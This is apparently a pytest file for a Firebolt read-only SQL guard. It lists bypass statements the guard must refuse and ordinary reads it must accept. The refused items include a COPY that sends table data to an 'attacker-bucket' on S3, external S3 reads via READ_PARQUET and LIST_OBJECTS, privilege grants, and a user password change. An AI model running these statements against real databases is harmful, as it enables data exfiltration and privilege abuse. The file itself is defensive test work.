"""Firebolt read-only guard: shared bypass corpus plus Firebolt-specific cases.

Symptom that motivated this: a keyword guard cannot see structure, so a
data-modifying CTE, ``SELECT ... INTO``, a second statement after ``;``,
and — Firebolt-specific — a SELECT over ``READ_PARQUET(...)`` /
``LIST_OBJECTS(...)`` (which makes the engine read arbitrary S3 locations
with caller-supplied credentials) all looked like reads. Each attack below
must be refused; each read must still run.
"""

from __future__ import annotations

import logging

import pytest
from datalic_db_core.read_only import ReadOnlyViolationError
from datalic_db_core.read_guard import ReadOnlyQueryError
from datalic_db_core.read_guard_corpus import BYPASS_ATTEMPTS, LEGITIMATE_READS

from datalic_firebolt.read_guard import enforce_firebolt_read_only, raise_if_not_read_only

DIALECT_BYPASSES = [
    "COPY INTO events FROM 's3://bucket/prefix/'",
    "COPY (SELECT * FROM events) TO 's3://attacker-bucket/'",
    "COPY events FROM 's3://x' WITH CREDENTIALS = (AWS_ACCESS_KEY_ID = 'a')",
    "START ENGINE big_engine",
    "STOP ENGINE reader_engine",
    "CREATE ENGINE e2",
    "ALTER ENGINE reader_engine SET NODES = 8",
    "DROP ENGINE reader_engine",
    "VACUUM events",
    "SET enable_result_cache = false",
    "USE DATABASE other_db",
    "USE ENGINE big_engine",
    "CREATE EXTERNAL TABLE ex (a INT) URL = 's3://b/' OBJECT_PATTERN = '*' TYPE = (PARQUET)",
    "GRANT USAGE ON DATABASE db TO reader",
    "CREATE ROLE admin2",
    "ALTER USER u SET PASSWORD = 'x'",
    "ALTER DATABASE db SET DEFAULT_ENGINE = big_engine",
    "CANCEL QUERY WHERE query_id = 'abc'",
    "INSERT INTO events SELECT * FROM events",
    "UPDATE events SET a = 1",
    "SELECT * FROM read_parquet(location => 's3://bucket/x.parquet')",
    "SELECT * FROM READ_CSV(url => 's3://bucket/x.csv')",
    "SELECT * FROM list_objects(url => 's3://bucket/')",
    "SELECT * FROM read_iceberg(location => 'loc')",
    "SELECT * FROM read_avro(url => 's3://bucket/x.avro')",
    'SELECT * FROM "read_parquet"(location => \'s3://x\')',
    "SELECT * FROM public.read_csv(url => 's3://x')",
    "SELECT e.* FROM events e JOIN read_parquet('s3://b/x') AS r ON e.id = r.id",
    "WITH x AS (SELECT * FROM list_objects(url => 's3://b/')) SELECT * FROM x",
    "EXPLAIN (ANALYZE) SELECT * FROM events",
]

DIALECT_READS = [
    "SELECT a::TEXT, ARRAY_AGG(b) FROM events GROUP BY a",
    "SELECT DATE_TRUNC('month', ts) AS m, COUNT(*) FROM events GROUP BY 1 ORDER BY 1",
    "SELECT * FROM events WHERE name ILIKE '%x%' LIMIT 10 OFFSET 5",
    "SELECT APPROX_COUNT_DISTINCT(user_id) FROM events",
    "SELECT * FROM information_schema.tables WHERE table_schema = 'public'",
    "SELECT * FROM generate_series(1, 10)",
    "SELECT ts AT TIME ZONE 'UTC' FROM events",
    "SELECT 'read_parquet(x)' AS note FROM events",
    "SELECT read_count FROM events",
    "EXPLAIN SELECT * FROM events",
    "SHOW TABLES",
]


@pytest.fixture(autouse=True)
def _quiet(caplog):
    caplog.set_level(logging.ERROR)


@pytest.mark.parametrize("sql", [*BYPASS_ATTEMPTS, *DIALECT_BYPASSES])
def test_bypass_is_refused(sql):
    with pytest.raises(ReadOnlyQueryError):
        enforce_firebolt_read_only(sql)


@pytest.mark.parametrize("sql", DIALECT_BYPASSES)
def test_bypass_is_refused_with_the_canonical_read_only_error(sql):
    with pytest.raises(ReadOnlyViolationError):
        raise_if_not_read_only(sql)


@pytest.mark.parametrize("sql", [*LEGITIMATE_READS, *DIALECT_READS])
def test_legitimate_read_is_accepted(sql):
    enforce_firebolt_read_only(sql)
    raise_if_not_read_only(sql)
